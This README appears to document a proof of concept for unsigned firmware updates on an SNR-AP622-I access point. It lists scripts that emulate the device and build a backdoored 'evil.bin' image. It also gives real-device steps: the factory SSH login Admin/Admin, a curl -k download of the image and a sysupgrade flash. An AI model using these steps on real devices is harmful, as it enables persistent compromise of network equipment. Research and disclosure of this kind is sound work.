# PoC — SNR-AP622-I (B15-13): unsigned firmware update

Firmware: `NWS-SNR-AP622-I-1.2.6-2612021341-e0c4572b.bin`
(SHA-256 `f9841c65bfde6c3e87978d8a7c3eb52db21c7609909363de7d177f7c7b59cca8`).
Everything here runs on the analysis host (x86_64, QEMU 10.2, conda env `iotverify`, `cpio`,
`openssl`, `node` for `tools/shot/shot.py`). No real device and no third-party host is involved.

## Contents
```
emu/reproduce.sh      # unpack -> craft -> build VM -> run -> evidence -> screenshots
emu/unpack.sh         # tar + unsquashfs into <scratch>/{unpack,rootfs}
emu/craft.sh          # builds evil.bin (backdoored rootfs, forged metadata) and ctrl_otherboard.bin
emu/fit_parse.py      # dumps the FIT tree of the vendor kernel member
emu/build.sh          # Debian kernel modules, DTB (model = SNR-AP622-I), rootfs cpio + lab files
emu/{board.py,pack.py}
emu/init.sh           # guest /init: load virtio modules, file-backed factory data, exec /sbin/init
emu/poc.sh            # guest driver: account state, sysupgrade -T checks, curl -k, wlc_upgrade
emu/run_vm.py         # one qemu-system-aarch64 VM + fake HTTPS update server in `unshare -Urn`
emu/host_evidence.py  # static / qemu-user evidence (vendor fwtool on the forged images)
emu/shots_*.py        # render image/*.png
emu/evidence/         # raw logs of the quoted run (README_evidence.txt lists the files)
```

## Run
```sh
bash emu/reproduce.sh <firmware.bin> <report_dir> <scratch_dir>   # ~3 minutes, one VM at a time
rm -rf <scratch_dir>
```
`reproduce.sh` downloads the Debian bookworm arm64 netboot kernel `6.1.0-50-arm64` and its
initrd (SHA-256 pinned in the script) because the vendor kernel has no driver for the QEMU
`virt` console/network; the userland is the unmodified vendor rootfs.

## What the PoC image is
`evil.bin` keeps the vendor `CONTROL` and `kernel` members and replaces `root` by the vendor
SquashFS plus one file, `/etc/init.d/poc_backdoor` (`START=96`, writes `/etc/poc_backdoor` at
boot), with `/etc/openwrt_release` set to `9.9.9`. The fwtool trailer is appended with the
vendor's own `usr/bin/fwtool` (AArch64) under `qemu-aarch64`, so the metadata
(`supported_devices: ["snr-ap622-i"]`, `version: "9.9.9"`) passes `fwtool_check_image`.
The image used in the quoted run has SHA-256
`61de6f66749ce32db840090f98f9224fb4a9ae9c363406f8725e2f22827c53b3` (a rebuild differs only in
SquashFS timestamps).

## On a real device
1. Serve `evil.bin` from any HTTP/HTTPS server (a self-signed certificate is accepted because the
   download runs `curl -k`).
2. Either an administrator runs `upgrade https://<server>/evil.bin` on the device CLI, or the
   factory SSH account is used: `ssh Admin@<device>` / `Admin` (uid 0), then
   `curl -k -o /tmp/x.bin https://<server>/evil.bin && sysupgrade /tmp/x.bin`.
3. The device flashes the image and reboots; `/etc/poc_backdoor` exists afterwards.

## Not covered by the emulation
QEMU `virt` has no NAND flash and the Debian kernel has no MTD device driver, so the final
`ubiupdatevol` writes fail with `UBI is not present in the system` and the reboot into the
backdoored firmware is not shown. The Web upload endpoint and the ubus task path were not run.
